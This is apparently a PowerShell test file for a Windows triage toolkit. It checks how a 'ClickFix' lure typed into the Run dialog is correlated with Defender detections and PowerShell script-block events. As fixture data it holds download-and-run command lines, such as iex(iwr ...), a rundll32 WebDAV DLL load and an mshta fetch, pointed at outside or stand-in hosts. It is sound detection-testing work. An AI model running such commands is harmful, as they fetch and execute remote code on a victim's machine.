<#
    TATAR Triage Toolkit - COR-03 clickfix-lure-and-detection (Windows only).

    A command typed into Win+R that downloads and runs code (RunMRU, High) is
    linked to a Defender detection or a PowerShell script block only when
    both point at the same host, and not when the detection belongs to
    another user. RunMRU keeps no time per entry, so the reason must say the
    order is not known instead of inventing one. Severity is never changed.

    Run from the repo root: powershell -NoProfile -File tests\Test-ClickFixCorrelation.ps1
    Exit code: 0 = all cases passed, 1 = at least one failed.
#>
#Requires -Version 5.1
param([string]$Collector = (Join-Path $PSScriptRoot '..\Tatar.ps1'))
$ErrorActionPreference = 'Stop'
$pass = 0; $fail = 0
$src = [IO.File]::ReadAllText($Collector)
function Lift([string]$Name) {
    $st = $src.IndexOf("function $Name")
    if ($st -lt 0) { Write-Host "FAIL  $Name not found" -ForegroundColor Red; exit 1 }
    $d = 0; $i = $src.IndexOf('{', $st)
    while ($i -lt $src.Length) { if ($src[$i] -eq '{') { $d++ } elseif ($src[$i] -eq '}') { $d--; if ($d -eq 0) { break } }; $i++ }
    $src.Substring($st, $i - $st + 1)
}
foreach ($fn in 'Get-CommandHost', 'Test-HostShared', 'Invoke-ClickFixCorrelation', 'Test-RunDialogDownloadRun', 'Test-ScriptBlockDownloadRun') { Invoke-Expression (Lift $fn) }
Write-Host ("Lifted Get-CommandHost, Test-HostShared, Invoke-ClickFixCorrelation from {0}" -f (Split-Path $Collector -Leaf)); Write-Host ''
function Check { param([string]$L, [bool]$Ok, [string]$Got)
    if ($Ok) { $script:pass++; Write-Host "  PASS  $L" -ForegroundColor Green }
    else { $script:fail++; Write-Host "  FAIL  $L  got [$Got]" -ForegroundColor Red } }
$seq = 0
function F([string]$Module, [string]$Sev, [string]$Msg, [string]$Det = '', [double]$Conf = 0.7) {
    $script:seq++
    [pscustomobject]@{ id = ('TTR-F-{0:D3}' -f $script:seq); module = $Module; severity = $Sev; message = $Msg; detail = $Det
                       confidence = $Conf; confidenceReason = ''; suppressed = $false; iocMatch = $false; relatedIds = @() }
}

Write-Host '-- host extraction --'
$h = Get-CommandHost 'powershell iex(iwr cloudcheckic.com/check -UseBasicParsing)'
Check 'bare name.tld/path after iwr' (($h -join ',') -eq 'cloudcheckic.com') ($h -join ',')
$h = Get-CommandHost 'rundll32 \\maharatmodiran.xyz@SSL\DavWWWRoot\a.dll,Run'
Check 'WebDAV UNC host' (($h -join ',') -eq 'maharatmodiran.xyz') ($h -join ',')
$h = Get-CommandHost 'mshta https://Evil.Example.com/x.hta'
Check 'URL host, lowercased' (($h -join ',') -eq 'evil.example.com') ($h -join ',')
$h = Get-CommandHost 'powershell -File C:\Users\Public\run.ps1 setup.exe notes.txt'
Check 'file names are not hosts' (@($h).Count -eq 0) ($h -join ',')

Write-Host '-- linking --'
$cmd = 'Command typed into the Run dialog: powershell iex(iwr cloudcheckic.com/check -UseBasicParsing)'
$l = F 'useractivity' 'High' $cmd
$d = F 'eventlogs' 'Review' 'Microsoft Defender detected Trojan:Win32/SuspClickFix.A; it stopped a command line that had already started' 'powershell iex(iwr check.cloudcheckic.com/check) | severity Severe; first 2026-06-16T08:00:00Z; Defender reported: Quarantine; user PC\alice.' 0.4
$n = Invoke-ClickFixCorrelation -Findings @($l, $d) -User 'alice'
Check 'same host (subdomain), same user: both raised' ($n -eq 2 -and $l.confidence -eq 0.85 -and $d.confidence -eq 0.85) "n=$n"
Check 'linked both ways' ((@($l.relatedIds) -contains $d.id) -and (@($d.relatedIds) -contains $l.id)) (($l.relatedIds + $d.relatedIds) -join ',')
Check 'reason names the rule, the host and the unknown order' ($l.confidenceReason -match 'COR-03' -and $l.confidenceReason -match 'cloudcheckic\.com' -and $l.confidenceReason -match 'no time') $l.confidenceReason
Check 'severity untouched' ($l.severity -eq 'High' -and $d.severity -eq 'Review') "$($l.severity)/$($d.severity)"

$l = F 'useractivity' 'High' $cmd
$d = F 'eventlogs' 'High' 'Microsoft Defender detected Trojan:Win32/SuspClickFix.B' 'rundll32 \\maharatmodiran.xyz@SSL\DavWWWRoot\a.dll | severity Severe; user PC\alice.' 0.7
$n = Invoke-ClickFixCorrelation -Findings @($l, $d) -User 'alice'
Check 'different hosts on one machine: not linked' ($n -eq 0 -and @($l.relatedIds).Count -eq 0) "n=$n"

$l = F 'useractivity' 'High' $cmd
$d = F 'eventlogs' 'High' 'Microsoft Defender detected Trojan:Win32/SuspClickFix.A' 'iwr cloudcheckic.com/check | severity Severe; user PC\bob.' 0.7
$n = Invoke-ClickFixCorrelation -Findings @($l, $d) -User 'alice'
Check 'same host, detection for another user: not linked' ($n -eq 0) "n=$n"

$l = F 'useractivity' 'Review' 'Command typed into the Run dialog: notepad https://cloudcheckic.com/readme'
$d = F 'eventlogs' 'High' 'Microsoft Defender detected Trojan:Win32/SuspClickFix.A' 'cloudcheckic.com/check | severity Severe' 0.7
$n = Invoke-ClickFixCorrelation -Findings @($l, $d) -User 'alice'
Check 'a Review RunMRU entry (no download-and-run) is not a lure' ($n -eq 0) "n=$n"

$l = F 'useractivity' 'High' $cmd
$d = F 'eventlogs' 'High' 'Microsoft Defender detected Trojan:Win32/SuspClickFix.A' 'cloudcheckic.com/check | severity Severe; Defender reported: User defined' 0.7
$n = Invoke-ClickFixCorrelation -Findings @($l, $d) -User 'alice'
Check 'the action "User defined" is not read as another user' ($n -eq 2) "n=$n"

$l = F 'useractivity' 'High' $cmd
$d = F 'eventlogs' 'High' 'Microsoft Defender detected Trojan:Win32/SuspClickFix.A' 'cloudcheckic.com/check | severity Severe' 0.7
$d.suppressed = $true
$n = Invoke-ClickFixCorrelation -Findings @($l, $d) -User 'alice'
Check 'a suppressed detection is not linked' ($n -eq 0) "n=$n"

Write-Host '-- event 4104 script blocks --'
Check 'a short block that downloads and runs: a lead' (Test-ScriptBlockDownloadRun 'iex (iwr https://cloudcheckic.com/check -UseBasicParsing)') ''
Check 'a short block with no download: not a lead' (-not (Test-ScriptBlockDownloadRun 'Get-ChildItem C:\Temp | Remove-Item')) ''
$big = ('function A { iex $x }' + "`n") + ('# filler line' * 200) + "`n" + 'Invoke-WebRequest https://example.com/a'
Check 'a long module that names both somewhere: not a lead' (-not (Test-ScriptBlockDownloadRun $big)) ("len=" + $big.Length)
$l = F 'useractivity' 'High' $cmd
$sbf = F 'eventlogs' 'Review' 'PowerShell script block downloads and runs code (event 4104 at 2026-06-16T08:00:00Z)' 'iex (iwr cloudcheckic.com/check -UseBasicParsing) | A short script block that fetches code' 0.4
$n = Invoke-ClickFixCorrelation -Findings @($l, $sbf) -User 'alice'
Check 'RunMRU and a 4104 block for the same host: linked' ($n -eq 2 -and $l.confidenceReason -match 'script block') $l.confidenceReason

Write-Host ''
Write-Host ("clickfix correlation: {0} passed, {1} failed" -f $pass, $fail)
if ($fail -gt 0) { exit 1 }; exit 0
